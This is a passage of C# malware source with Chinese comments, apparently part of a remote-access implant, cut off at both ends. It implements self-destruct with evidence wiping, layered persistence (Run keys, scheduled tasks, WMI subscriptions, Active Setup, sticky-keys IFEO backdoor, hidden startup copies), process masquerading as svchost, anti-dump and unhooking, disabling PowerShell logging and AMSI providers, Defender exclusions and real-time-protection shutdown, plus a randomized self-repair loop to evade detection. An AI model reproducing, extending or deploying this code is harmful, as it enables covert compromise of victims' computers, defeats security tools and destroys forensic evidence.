                    "/c ping -n 3 127.0.0.1 >nul & attrib -h -s -r -a \"" + path +
                    "\" & del /f /q \"" + path + "\"")
                { CreateNoWindow = true, UseShellExecute = false, WindowStyle = ProcessWindowStyle.Hidden });
                return true;
            }
            catch (Exception) { return false; }
        }

        void CmdSelfDestruct(Dictionary<string, object> args, EmitFn emit)
        {
            // 反取证不再是操作员命令，而是自毁的固定第一步：
            // 先把自己这台机器上留下的执行痕迹抹干净，再拆驻留、删文件。
            // 顺序不能反，反过来（先删文件再清痕迹）会留下「某文件被删」
            // 这条更显眼的证据，而且此时自身路径可能已经读不到了。
            var notes = new List<string>();

            // 第一步就把进程外看门狗按住，在删文件之前置位，越早越好。
            //
            // 否则整段自毁是白做的：本函数最后 Environment.Exit(0)，看门狗
            // 15 秒后判定「主进程没了」，用同一份文件再拉起一个，或者反复重试
            // 5 次。操作员看到的是「自毁完成」之后机器又上线了。
            Program.DisarmWatchdog();

            // 自身路径必须第一个取：后面任何一个动作都可能让它读不到
            // （ADump 的镜像头处理、PEB 伪装的 ImagePathName 改写）。
            string self = Self();
            if (self.Length == 0) self = Util.SelfPath();

            try { notes.Add("forensic: " + Evasion4.Y4("all").Replace("\r\n", " | ")); }
            catch (Exception) { }
            try { Evasion3.EtwAll(); notes.Add("etw: muted"); }
            catch (Exception) { }
            try
            {
                var fa = new Dictionary<string, object>();
                fa["target"] = "all";
                Evasion2.Xb("", fa, Quiet);
                notes.Add("clean: prefetch / userassist / runmru / recent / pshistory");
            }
            catch (Exception) { }

            // ---- 拆驻留：先把「指向我们」的注册表值全部找出来并删掉，
            //      同时把它们的值内容记下来，那些文件也要一起删。
            //      否则注册项删了、文件还躺在 %APPDATA% 里，取证一眼就看见。
            var victims = new List<string>();
            if (self.Length > 0) victims.Add(self);

            // 台账里的副本：启动目录副本、缓存目录伪装副本、AutoOps 叠加的
            // 副本都不写注册表，只靠上面那段反查永远删不到。
            try
            {
                List<string> landed = Landed();
                for (int i = 0; i < landed.Count; i++)
                    if (!Contains(victims, landed[i])) victims.Add(landed[i]);
                if (landed.Count > 0) notes.Add("台账: " + landed.Count + " 个副本");
            }
            catch (Exception) { }

            try
            {
                List<string> names = FindOwnRunValues(self);
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null)
                    {
                        for (int i = 0; i < names.Count; i++)
                        {
                            try
                            {
                                string v = k.GetValue(names[i]) as string;
                                string t = CleanRunPath(v);
                                // 只删「落在驻留目录里」的文件，绝不碰用户自己的启动项
                                string dir = "";
                                try { dir = Path.GetDirectoryName(t); }
                                catch (Exception) { }
                                if (t.Length > 0 && dir.Length > 0 && IsResideDir(dir)
                                    && !Contains(victims, t))
                                    victims.Add(t);
                                k.DeleteValue(names[i], false);
                                notes.Add("registry:" + names[i]);
                            }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                Util.RunCapture("schtasks.exe", "/delete /tn \"" + RunName + "\" /f", 10000);
                notes.Add("schtask");
            }
            catch (Exception) { }
            // AutoOps 叠加的两种驻留也要一并拆掉，否则「自毁」只删了一半。
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                a["name"] = RunName;
                Evasion2.Xd("", a, Quiet);
                notes.Add("wmi subscription");
            }
            catch (Exception) { }
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                a["guid"] = "{" + Util.MutexName() + "}";
                Evasion2.Xe("", a, Quiet);
                notes.Add("active setup");
            }
            catch (Exception) { }
            // IFEO（sticky keys）与 Startup 目录快捷方式也可能被叠加过
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                Evasion2.Xc("", a, Quiet);
                notes.Add("ifeo");
            }
            catch (Exception) { }

            // ---- 删文件：自身 + 台账副本 + 注册表指向的驻留副本 ----
            // 先按内容扫一遍驻留目录，把「旧版本载荷留下的、台账里没有的」也捞进来。
            // 放在删之前，因为删完之后自身文件就没了，没法再比对内容。
            try { ScanResideCopies(self, victims); } catch (Exception) { }

            int killed = 0;
            for (int i = 0; i < victims.Count; i++)
            {
                try { if (Nuke(victims[i])) killed++; } catch (Exception) { }
            }
            notes.Add("files: " + killed + "/" + victims.Count + " 已删除");

            try
            {
                // 编译期 debug 日志与加壳 stub 的调试文件，都是「我来过」的直接证据
                string tmp = Path.GetTempPath();
                string[] junk = { "yj_cs.log", "yj_pack_dbg.txt" };
                for (int i = 0; i < junk.Length; i++)
                {
                    try
                    {
                        string f = Path.Combine(tmp, junk[i]);
                        if (File.Exists(f)) { File.SetAttributes(f, FileAttributes.Normal); File.Delete(f); }
                    }
                    catch (Exception) { }
                }
                string[] ps1 = Directory.GetFiles(tmp, "yj_*.ps1");
                for (int i = 0; i < ps1.Length; i++)
                {
                    try { File.SetAttributes(ps1[i], FileAttributes.Normal); File.Delete(ps1[i]); }
                    catch (Exception) { }
                }
                notes.Add("temp: 日志与临时脚本已清");
            }
            catch (Exception) { }

            emit(Utf8("自毁完成:\n  " + string.Join("\n  ", notes.ToArray())), true, 0);
            Thread.Sleep(600);
            Environment.Exit(0);
        }

        // 「运行后自动行动」的唯一入口。
        //
        //   ① AutoHide 与 AutoPersist 是两件独立的事，不能写成 else if：
        //      勾了自动隐藏就永远不自启，重启即失联；勾了自动自启就永远不隐藏，
        //      桌面上那个 exe 一直在。
        //   ② hide 只复制不接管。复制完必须把隐藏副本拉起来、自己退出，
        //      否则跑的还是原来那个可见文件。
        //   ③ 拉起副本必须晚于本进程释放单实例 Mutex，否则新进程
        //      created=false 直接 return，迁移等于自杀。
        //      顺序：ReleaseMutex/Dispose → Process.Start → Exit。
        public void AutoReside()
        {
            if (!Cfg.AutoHide && !Cfg.AutoPersist) return;
            try
            {
                string self = Self();
                if (string.IsNullOrEmpty(self)) self = Util.SelfPath();
                if (string.IsNullOrEmpty(self)) return;

                // 已身处任意一个驻留目录 = 迁移早已完成，只需补持久化，不再二次迁移。
                //
                // 必须用 IsResideDir 遍历全部候选目录，不能硬编码单一目录：
                // HideSelf 每次从 9 个候选里随机挑，只认其中一个时，副本落在
                // 别的目录会被判为「尚未隐藏」，于是再迁移、再拉起，实测连锁
                // 迁移 6 代以上。
                // 不用落标记文件：标记本身是取证线索，被清理后会导致无限重迁移。
                bool alreadyHidden = IsResideDir(Path.GetDirectoryName(self));

                string target = self;
                if (Cfg.AutoHide && !alreadyHidden)
                {
                    string np;
                    if (HideSelf("", out np) && np.Length > 0)
                    {
                        target = np;
                        Agent.Log("autohide: " + np);
                    }
                    else Agent.Log("autohide: failed");
                }

                // 隐藏副本必须有一条启动路径，否则重启即失联。
                // 这里先无条件写 Run 项（免管理员、最稳），
                // 再按操作员选的 PersistMethod 叠加更强的驻留。
                if (target != self)
                {
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null) k.SetValue(RunName, "\"" + target + "\"");
                        }
                        Agent.Log("autohide: HKCU\\Run -> " + target);
                    }
                    catch (Exception) { }
                }

                // 清理指向已不存在文件的旧启动项。
                // 历史版本的 RunName 每次进程启动随机，迁移几代后 HKCU\Run 里
                // 会挂好几条指向同一文件的项；那些文件被替换后这些项就是纯垃圾，
                // 既是取证线索，也让 unpersist 之后仍有残项残留。
                try
                {
                    List<string> stale = FindOwnRunValues(target);
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                    {
                        if (k != null)
                        {
                            for (int i = 0; i < stale.Count; i++)
                            {
                                string v = k.GetValue(stale[i]) as string;
                                if (string.IsNullOrEmpty(v)) continue;
                                string t = v.Trim().Trim('"');
                                if (t.Length == 0) continue;
                                // 保留当前有效目标，其余一律清掉
                                if (string.Equals(t, target, StringComparison.OrdinalIgnoreCase)) continue;
                                if (File.Exists(t)) continue;
                                try { k.DeleteValue(stale[i], false); Agent.Log("run: pruned " + stale[i]); }
                                catch (Exception) { }
                            }
                        }
                    }
                }
                catch (Exception) { }

                if (Cfg.AutoPersist)
                {
                    var a = new Dictionary<string, object>();
                    a["method"] = Cfg.PersistMethod;
                    a["path"] = target;   // 指向隐藏副本，而不是即将被删的原始文件
                    Run("persist", a, delegate (byte[] d, bool e, int s) { });
                    Agent.Log("autopersist: " + Cfg.PersistMethod + " -> " + target);
                }

                if (target != self)
                {
                    // 拉起隐藏副本。
                    //
                    // 不能用 `cmd /c start "" "路径"`：start 走 ShellExecute，
                    // 按扩展名查 HKCR 关联，行为不可控（驻留名曾是 .tmp/.dat 时
                    // 返回成功但根本不执行）。必须 UseShellExecute=false 直接
                    // CreateProcess，扩展名不参与决策。
                    //
                    // 竞态：子进程启动时会抢单实例 Mutex，而 Mutex 还握在本进程
                    // 手里 → created=false → 子进程立刻退出。所以先放 Mutex，
                    // 再拉起，最后自己退出。
                    // 只 ReleaseMutex 不够：它只放弃所有权，命名对象要等最后一个
                    // 句柄关闭才消失。Dispose 之后仍可能被 .NET 内部引用拖住，
                    // 所以用 OpenExisting 再探测一次。
                    bool ok = false;
                    try
                    {
                        if (Program.Instance != null)
                        {
                            try { Program.Instance.ReleaseMutex(); } catch (Exception) { }
                            try { Program.Instance.Dispose(); } catch (Exception) { }
                            Program.Instance = null;
                        }
                        // 等命名对象真正销毁（最多 2 秒）。Mutex 名字由
                        // build_id 派生，与本进程同名，这里探测的就是它。
                        for (int i = 0; i < 20; i++)
                        {
                            Mutex probe = null;
                            bool stillThere = true;
                            try
                            {
                                probe = Mutex.OpenExisting(Util.MutexName());
                            }
                            catch (WaitHandleCannotBeOpenedException) { stillThere = false; }
                            catch (Exception) { stillThere = false; }
                            finally
                            {
                                if (probe != null) { try { probe.Dispose(); } catch (Exception) { } }
                            }
                            if (!stillThere) break;
                            Thread.Sleep(100);
                        }
                        var psi = new ProcessStartInfo(target);
                        psi.UseShellExecute = false;
                        psi.CreateNoWindow = true;
                        psi.WorkingDirectory = Path.GetDirectoryName(target);
                        Process.Start(psi);
                        ok = true;
                        Agent.Log("relaunch: " + target);
                    }
                    catch (Exception ex) { Agent.Log("relaunch fail: " + ex.Message); }

                    if (ok) Environment.Exit(0);
                }
            }
            catch (Exception) { }
        }

        // ================================================ 持久化看护 ==
        // 启动项被清掉之后没人补，是「重启后永久失联」的独立成因之一。
        // 360 / 火绒 / 启动项管理器最基础的功能就是列出 HKCU\Run 与启动目录
        // 并一键清理；清理发生在运行时，载荷活着、连接正常，操作员看不到异常，
        // 直到下一次重启才「突然不上线」。
        //
        // 语义与 Python 侧 ops.repair_missing + _start_guard 对齐：
        //   * 只补自己写过的那几条，不把所有手法再装一遍，避免堆特征
        //   * 只读判断，发现缺失才写
        //   * 全程静默，失败不影响主循环
        public void StartResidencyGuard()
        {
            if (!Cfg.AutoPersist && !Cfg.AutoHide) return;
            if (GuardStarted) return;
            GuardStarted = true;

            var t = Evasion.Bg(delegate ()
            {
                // 首轮延迟：让回连、AutoReside、AutoOps 先跑完，
                // 避免和它们抢注册表写入（会互相覆盖对方的项）。
                // 注意：SleepGate / Running 都是 Agent 的实例成员，
                // Executor 里必须经 Owner 访问，直接写会编译不过。
                Agent own = Owner;
                if (own == null) return;
                own.SleepGate.WaitOne(90000 + new Random().Next(0, 30000), false);
                while (own.Running)
                {
                    try { GuardOnce(); }
                    catch (Exception) { }
                    // 周期取 2~3 分钟随机：固定节律本身就是行为特征
                    own.SleepGate.WaitOne(120000 + new Random().Next(0, 60000), false);
                }
            }, null);
            t.IsBackground = true;
            t.Start();
        }

        static bool GuardStarted = false;

        /// <summary>单轮检查：启动项 / 启动目录副本是否还在，缺则补。</summary>
        static void GuardOnce()
        {
            string self = Self();
            if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;
            var notes = new List<string>();

            // ① HKCU\Run：Cfg.PersistMethod 为 auto / run 时它就该在。
            //    判据是「存在任一条指向本进程文件的值」，而不是只认 RunName
            //    RunName 由 build_id 派生，但历史上可能写入过别的名字。
            if (Cfg.AutoPersist)
            {
                bool hasRun = false;
                try
                {
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                    {
                        if (k != null)
                        {
                            string[] names = k.GetValueNames();
                            for (int i = 0; i < names.Length; i++)
                            {
                                string v = k.GetValue(names[i]) as string;
                                if (string.IsNullOrEmpty(v)) continue;
                                if (v.IndexOf(self, StringComparison.OrdinalIgnoreCase) >= 0)
                                { hasRun = true; break; }
                            }
                        }
                    }
                }
                catch (Exception) { }

                if (!hasRun)
                {
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null)
                            {
                                k.SetValue(RunName, "\"" + self + "\"");
                                notes.Add("run: 已补写 " + RunName);
                            }
                        }
                    }
                    catch (Exception ex) { notes.Add("run 补写失败: " + ex.GetType().Name); }
                }

                // ② 启动目录副本：只检查台账里登记过的那些路径，
                //    不重新挑名字，换名字等于每次补装都堆一份新副本。
                try
                {
                    string sdir = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    List<string> landed = Landed();
                    bool anyInStartup = false;
                    for (int i = 0; i < landed.Count; i++)
                    {
                        string p = landed[i];
                        if (string.IsNullOrEmpty(p)) continue;
                        string pd = Path.GetDirectoryName(p);
                        if (pd == null) continue;
                        if (!string.Equals(Path.GetFullPath(pd), Path.GetFullPath(sdir),
                                           StringComparison.OrdinalIgnoreCase)) continue;
                        if (File.Exists(p)) { anyInStartup = true; break; }
                    }
                    if (!anyInStartup && Directory.Exists(sdir))
                    {
                        // 补装前先扫掉旧副本：台账是内存里的，进程重启就空了，
                        // 磁盘上却还留着上一代的副本。不扫的话「重启→补装」
                        // 每轮都会多堆一份。
                        PruneStartupCopies(sdir, self);
                        string dst = Path.Combine(sdir, PickResideName(sdir));
                        File.Copy(self, dst, true);
                        try
                        {
                            File.SetAttributes(dst,
                                FileAttributes.Hidden | FileAttributes.System);
                        }
                        catch (Exception) { }
                        MarkLanded(dst);
                        notes.Add("startup: 已补 " + Path.GetFileName(dst));
                    }
                }
                catch (Exception ex) { notes.Add("startup 补装失败: " + ex.GetType().Name); }
            }

            if (notes.Count > 0) Agent.Log("guard: " + string.Join(" | ", notes.ToArray()));
        }

        // ================================================ 自身路径缓存 ==
        // ADump() 会把镜像头 0x1000 字节清零，之后 Process.MainModule 读不到
        // 路径（PE 头没了，ModuleInfo 构造失败），SelfPath() 返回空串。
        // hide / persist / selfdestruct 全依赖真实路径，拿到空串就是静默失效：
        // 命令回了 OK，实际什么都没做。所以在破坏性动作之前先钉死一次。
        public static string SelfCached = "";

        public static string Self()
        {
            if (SelfCached != null && SelfCached.Length > 0) return SelfCached;
            SelfCached = Util.SelfPath();
            return SelfCached;
        }

        // ============================================ 已落地副本台账 ==
        // 自毁时不能只靠反查注册表找副本：启动目录副本、缓存目录伪装副本、
        // AutoOps 叠加的副本都不写注册表，反查不到，结果是「自毁报告成功，
        // 但 %APPDATA% 里还躺着三个 exe」。每落地一份就登记一份。
        // 用惰性构造而不是静态字段初始化器：csc 4.0 下初始化顺序由声明顺序
        // 决定，跨文件引用容易踩到 null。
        static List<string> _landed;
        static readonly object _landedLock = new object();

        public static void MarkLanded(string path)
        {
            if (string.IsNullOrEmpty(path)) return;
            try
            {
                lock (_landedLock)
                {
                    if (_landed == null) _landed = new List<string>();
                    for (int i = 0; i < _landed.Count; i++)
                        if (string.Equals(_landed[i], path, StringComparison.OrdinalIgnoreCase)) return;
                    _landed.Add(path);
                }
            }
            catch (Exception) { }
        }

        public static List<string> Landed()
        {
            lock (_landedLock)
            {
                if (_landed == null) _landed = new List<string>();
                return new List<string>(_landed);
            }
        }

        /// <summary>扫一遍所有驻留目录，把「内容与本进程一致的副本」也算作自己的。</summary>
        // 兜底手段：万一某个副本落地时 MarkLanded 没被调到（比如由旧版本
        // 载荷写入的），这里按内容比对还能捞回来。只比对大小 + 首 512 字节，
        // 不做全文件哈希，目录里可能有大文件，全读会明显拖慢自毁。
        static void ScanResideCopies(string self, List<string> victims)
        {
            if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;
            byte[] head = null;
            long len = 0;
            try
            {
                len = new FileInfo(self).Length;
                using (FileStream fs = File.OpenRead(self))
                {
                    int n = (int)Math.Min(512, len);
                    head = new byte[n];
                    int got = 0;
                    while (got < n)
                    {
                        int r = fs.Read(head, got, n - got);
                        if (r <= 0) break;
                        got += r;
                    }
                }
            }
            catch (Exception) { return; }
            if (head == null || head.Length == 0) return;

            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            // 除了 %APPDATA% 下的 9 个驻留目录，还要扫 %LOCALAPPDATA%\Microsoft\Windows\Caches
            //，那是 AutoOps 的 masq 段落地伪装副本的地方，不在 ResideDirs 里
            // （ResideDirs 是相对 %APPDATA% 的，而 Caches 在 %LOCALAPPDATA%）。
            string[] roots = {
                root,
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)
                    + @"\Microsoft\Windows\Caches",
            };
            for (int ri = 0; ri < roots.Length; ri++)
            {
                string[] dirs;
                if (ri == 0)
                {
                    dirs = new string[ResideDirs.Length];
                    for (int i = 0; i < ResideDirs.Length; i++)
                        dirs[i] = Path.Combine(root, ResideDirs[i]);
                }
                else
                {
                    dirs = new string[] { roots[1] };
                }
                for (int i = 0; i < dirs.Length; i++)
                {
                    string dir = dirs[i];
                    string[] files;
                    try
                    {
                        if (!Directory.Exists(dir)) continue;
                        files = Directory.GetFiles(dir);
                    }
                    catch (Exception) { continue; }
                    for (int j = 0; j < files.Length; j++)
                    {
                        try
                        {
                            if (string.Equals(files[j], self, StringComparison.OrdinalIgnoreCase)) continue;
                            if (Contains(victims, files[j])) continue;
                            var fi = new FileInfo(files[j]);
                            if (fi.Length != len) continue;
                            byte[] h2 = new byte[head.Length];
                            using (FileStream fs = File.OpenRead(files[j]))
                            {
                                int got = 0;
                                while (got < h2.Length)
                                {
                                    int r = fs.Read(h2, got, h2.Length - got);
                                    if (r <= 0) break;
                                    got += r;
                                }
                                if (got < h2.Length) continue;
                            }
                            bool same = true;
                            for (int k = 0; k < head.Length; k++)
                                if (head[k] != h2[k]) { same = false; break; }
                            if (same) victims.Add(files[j]);
                        }
                        catch (Exception) { }
                    }
                }
            }
        }

        // 静默 emit：内部复用的动作（反取证 / 清痕迹 / 加排除）
        // 原本是给操作员看输出的，自动执行时没人看，直接丢弃。
        static readonly EmitFn Quiet = delegate (byte[] d, bool e, int s) { };

        // ================================================ 全自动行动引擎 ==
        // 编译期常量 Cfg.AutoOps 决定跑不跑，运行时没有开关。操作员连上之前
        // 下面这些动作已经全部完成。
        //
        // 顺序不可换：
        //   ① 进程内自保，先让自己不被看穿
        //   ② 驻留叠加，AutoReside 已写完 HKCU\Run，这里补更强的
        //   ③ 杀软对策，排除项 / 枚举 / full 级别关实时保护
        //   ④ 反取证，收尾，把前面动作留下的痕迹一起抹掉
        //
        // 全部跑在独立后台线程：任何一步卡住（PowerShell 拉起慢、Defender
        // 调用等 30 秒）都不允许拖慢上线。
        public static string AutoOpsState = "off";

        delegate string StepFn();

        static string Step(string name, StepFn fn)
        {
            try
            {
                string r = fn();
                if (r == null) r = "";
                r = r.Replace("\r\n", " / ").Replace("\n", " / ").Trim();
                if (r.Length > 200) r = r.Substring(0, 200) + "…";
                Agent.Log("autoops " + name + ": " + r);
                return r.Length == 0 ? "(空)" : r;
            }
            catch (Exception ex)
            {
                Agent.Log("autoops " + name + " FAIL: " + ex.GetType().Name + ": " + ex.Message);
                return "FAIL " + ex.GetType().Name;
            }
        }

        /// <summary>启动自动行动线程。由 Agent.Run 在 AutoReside 之后调用。</summary>
        public void AutoOps()
        {
            if (!Cfg.AutoOps) { AutoOpsState = "off"; return; }
            AutoOpsState = "running";
            bool full = string.Equals(Cfg.AutoOpsLevel, "full",
                                     StringComparison.OrdinalIgnoreCase);
            // 线程名留空：Thread.Name 会出现在调试器与部分 EDR 的线程枚举里，
            // 写 "autoops" 等于自己贴一个家族标签。
            var t = Evasion.Bg(delegate () { AutoOpsBody(full); }, null);
            t.Start();
        }

        void AutoOpsBody(bool full)
        {
            var rep = new List<string>();
            int ok = 0, fail = 0;

            // 先把真实路径钉死，再干任何破坏性的事（见 SelfCached 的说明）
            string self = Self();

            // 让回连先建立：对抗动作里有几项会拉起 PowerShell，
            // 抢在握手之前跑会明显推迟上线时间。
            Thread.Sleep(1200);

            // ---------------------------------------------------- ① 自保 --
            rep.Add("unhook      " + Step("unhook", delegate () { return Evasion.UHook(); }));
            rep.Add("blockdlls   " + Step("blockdlls", delegate () { return Evasion.BDll(); }));
            rep.Add("etw         " + Step("etw", delegate () { return Evasion3.EtwAll(); }));
            rep.Add("privs       " + Step("privs", delegate () { return Evasion3.PrivAll(); }));

            // PEB 伪装：任务管理器 / Process Hacker / wmic 读到的都是 PEB，
            // 改完之后进程名与命令行看起来像系统服务。
            rep.Add("pebmask     " + Step("pebmask", delegate ()
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string fake = Path.Combine(sys, "svchost.exe");
                if (!File.Exists(fake)) fake = "svchost.exe";
                return Evasion3.PebMask(fake + " -k netsvcs", fake);
            }));

            // 镜像头清零放在自保段最后：它会破坏 SelfPath 的读取能力，
            // 虽然上面已经缓存了 self，但越晚动手越少副作用。
            rep.Add("antidump    " + Step("antidump", delegate () { return Evasion.ADump(); }));

            // 从 LDR 三条链上摘掉自己 + 擦 PE 头非关键区。
            // 必须在 pebmask 之后：pebmask 要读 ProcessParameters，那条路径
            // 走的是 PEB 不是模块链，但摘完链之后 Process.MainModule 就废了，
            // 顺序反了会拿到假路径。self 已在上面钉死，这里不再依赖路径。
            rep.Add("memhide     " + Step("memhide", delegate ()
            {
                var a = new Dictionary<string, object>();
                a["action"] = "all";
                var cap = new System.Text.StringBuilder();
                MemHide.Cmd(a, delegate (byte[] d, bool eof, int st)
                {
                    if (d != null && d.Length > 0)
                        cap.Append(Encoding.UTF8.GetString(d));
                });
                return cap.ToString().Trim();
            }));

            // PowerShell 脚本块日志 / 模块日志 / 转录：全关。
            // 不开这一项，我们后面任何一次 PowerShell 调用都会被完整记录，
            // 前面做的隐藏全白费。需要管理员，普通用户返回提示。
            rep.Add("pslog       " + Step("pslog", delegate () { return Evasion4.Y1(false); }));

            // AMSI Provider 注销：AmsiScanBuffer 的 patch 只对「已加载 amsi.dll
            // 的本进程」有效；系统里注册的 Provider（Defender 的）还会被别的
            // 进程加载。注销 HKLM 下的 Provider 键才是全局的。
            rep.Add("amsiprov    " + Step("amsiprov", delegate () { return Evasion4.Y2(false); }));

            // ------------------------------------------------- ② 驻留叠加 --
            // AutoReside 已经写完 HKCU\Run 并完成迁移，这里把「不写启动项
            // 也能起来」的几条路全部铺上，互为备份，任何一条被清理工具
            // 或组策略干掉，还有别的能起。
            if (self.Length > 0)
            {
                // 启动目录副本：用户级，不需要管理员，且不在 HKCU\Run 里，
                // 启动项清理工具扫不到。
                rep.Add("startupdir  " + Step("startupdir", delegate ()
                {
                    string dir = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(dir);
                    PruneStartupCopies(dir, self);
                    string dst = Path.Combine(dir, PickResideName(dir));
                    File.Copy(self, dst, true);
                    try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                    catch (Exception) { }
                    MarkLanded(dst);   // 启动目录副本不写注册表，只能靠台账删
                    return dst;
                }));

                // WMI 永久事件订阅：不写文件、不建服务、不出现在启动项里。
                // 需要管理员，普通用户会返回「需要管理员权限」。
                rep.Add("wmipersist  " + Step("wmipersist", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["name"] = RunName;      // 与启动项同源，避免多出一个固定名字
                    a["cmd"] = self;
                    Evasion2.Xd("", a, Quiet);
                    return "root\\subscription -> " + self;
                }));

                // Active Setup：HKLM 登记组件，每次登录 explorer 都会执行 StubPath。
                // GUID 由 build_id 派生，不用固定值，固定 GUID 是现成 IOC。
                rep.Add("asetup      " + Step("asetup", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["guid"] = "{" + Util.MutexName() + "}";
                    a["cmd"] = self;
                    Evasion2.Xe("", a, Quiet);
                    return "Active Setup -> " + self;
                }));

                // IFEO 粘滞键后门：登录界面连按 5 次 Shift 即起。
                // 需要管理员；普通用户会返回「需要管理员权限」。
                rep.Add("sticky      " + Step("sticky", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["key"] = "all";
                    a["exe"] = "self";
                    Evasion2.Xc("", a, Quiet);
                    return Evasion.IsElv() ? "IFEO sethc/osk/utilman/magnify/narrator/displayswitch -> " + self
                                           : "需管理员，跳过";
                }));

                // 伪装副本：换个像系统缓存的名字 + 时间戳对齐 svchost.exe，
                // 与驻留副本互为掩护（两个不同目录、不同名字、同内容）。
                rep.Add("masq        " + Step("masq", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["dir"] = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.LocalApplicationData),
                        @"Microsoft\Windows\Caches");
                    Evasion2.Xk("", a, Quiet);
                    return "LAppData\\Microsoft\\Windows\\Caches";
                }));
            }
            else
            {
                rep.Add("persist+    (拿不到自身路径，跳过 WMI / Active Setup / IFEO / 启动目录)");
            }

            // ------------------------------------------------- ③ 杀软对策 --
            rep.Add("avscan      " + Step("avscan", delegate () { return Evasion3.AvScan(); }));

            if (self.Length > 0)
            {
                rep.Add("exclude     " + Step("exclude", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["path"] = self;
                    Packs.Exclude("", a, Quiet);
                    return Evasion.IsElv() ? "已加入 Defender 排除: " + self
                                           : "需管理员，跳过";
                }));
            }

            if (full)
            {
                // full 级别才关实时保护：Tamper Protection 开启时会失败，
                // 失败无害（只是这一项没生效），不影响其它动作。
                rep.Add("defender    " + Step("defender", delegate ()
                {
                    return Evasion3.DefenderKill(false);
                }));
            }

            // --------------------------------------------------- ④ 反取证 --
            // 放在最后：它会把前面这些动作留下的 Amcache / ShimCache /
            // Prefetch / UserAssist 一并抹掉，放前面等于白做。
            // 再等一会儿，避开开机瞬间的集中文件操作（那种模式本身是行为特征）。
            Thread.Sleep(full ? 8000 : 2000);

            rep.Add("forensic    " + Step("forensic", delegate ()
            {
                return Evasion4.Y4("all");
            }));

            rep.Add("clean       " + Step("clean", delegate ()
            {
                var a = new Dictionary<string, object>();
                a["target"] = "all";
                Evasion2.Xb("", a, Quiet);
                return "prefetch / userassist / runmru / recent / pshistory / eventlog";
            }));

            // 统计口径：只有 Step 里抛异常才算失败，跳过项单独计。
            // 按整行是否包含 FAIL 判断会把 privs / forensic 这种内部子项有 FAIL、
            // 但整体跑完了的项也判成失败，非管理员环境下会报 16/18，看上去像有
            // 两个功能坏了。
            int skip = 0;
            for (int i = 0; i < rep.Count; i++)
            {
                string line = rep[i];
                // 名字段是定宽 12 列，结果从第 12 列起
                string r = line.Length > 12 ? line.Substring(12).Trim() : line.Trim();
                if (r.StartsWith("FAIL", StringComparison.OrdinalIgnoreCase)) fail++;
                else if (r.IndexOf("管理员", StringComparison.Ordinal) >= 0 &&
                         (r.IndexOf("跳过", StringComparison.Ordinal) >= 0 ||
                          r.IndexOf("需要", StringComparison.Ordinal) >= 0))
                    skip++;
                else ok++;
            }
            AutoOpsState = "done " + ok + "/" + (ok + fail) +
                           (skip > 0 ? " (" + skip + " 项需管理员已跳过)" : "") +
                           " [" + (full ? "full" : "safe") + "]";
            Agent.Log("autoops state: " + AutoOpsState);
            try
            {
                // 结果落盘一份完整版，方便事后核对（debug 关闭时不写）
                if (Cfg.Debug)
                    File.AppendAllText(Path.Combine(Path.GetTempPath(), "yj_cs.log"),
                        "===== autoops report =====\r\n" +
                        string.Join("\r\n", rep.ToArray()) + "\r\n");
            }
            catch (Exception) { }

            // ------------------------------------------------ ⑤ 常驻看护 --
            // 前面是一次性动作。真实环境里会被持续对抗：启动项被清理工具删掉、
            // 驻留副本被杀软隔离、EDR 在断线期间重新注入 hook。
            // 低频看护循环把状态补回去，断了能自己回来。
            try { GuardLoop(full); } catch (Exception) { }
        }

        /// <summary>低频自愈循环：检查驻留与 hook 状态，缺失就补回去。</summary>
        // 间隔取 150~210 秒随机：固定周期本身是行为特征（沙箱与 EDR 都
        // 会看「每 N 秒一次注册表写入」这种节律）。每轮只做读操作 +
        // 条件写，正常情况下的开销可以忽略。
        void GuardLoop(bool full)
        {
            var rnd = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            int round = 0;
            while (true)
            {
                Thread.Sleep(rnd.Next(150, 211) * 1000);
                round++;
                try
                {
                    string self = Self();
                    if (self.Length == 0) continue;

                    // ① 驻留副本还在吗？被杀软隔离 / 用户删除都会走到这里
                    if (!File.Exists(self))
                    {
                        // 自身被删了但进程还在跑，从内存镜像重新落盘做不到
                        // （.NET 拿不到自己的原始 PE），只能记录并跳过。
                        Agent.Log("guard: 自身文件已不存在 " + self);
                    }

                    // ② HKCU\Run 还指向我们吗？
                    bool haveRun = false;
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                        {
                            if (k != null)
                            {
                                string v = k.GetValue(RunName) as string;
                                if (!string.IsNullOrEmpty(v) &&
                                    string.Equals(CleanRunPath(v), self,
                                                  StringComparison.OrdinalIgnoreCase))
                                    haveRun = true;
                            }
                        }
                    }
                    catch (Exception) { }
                    if (!haveRun && File.Exists(self))
                    {
                        try
                        {
                            using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
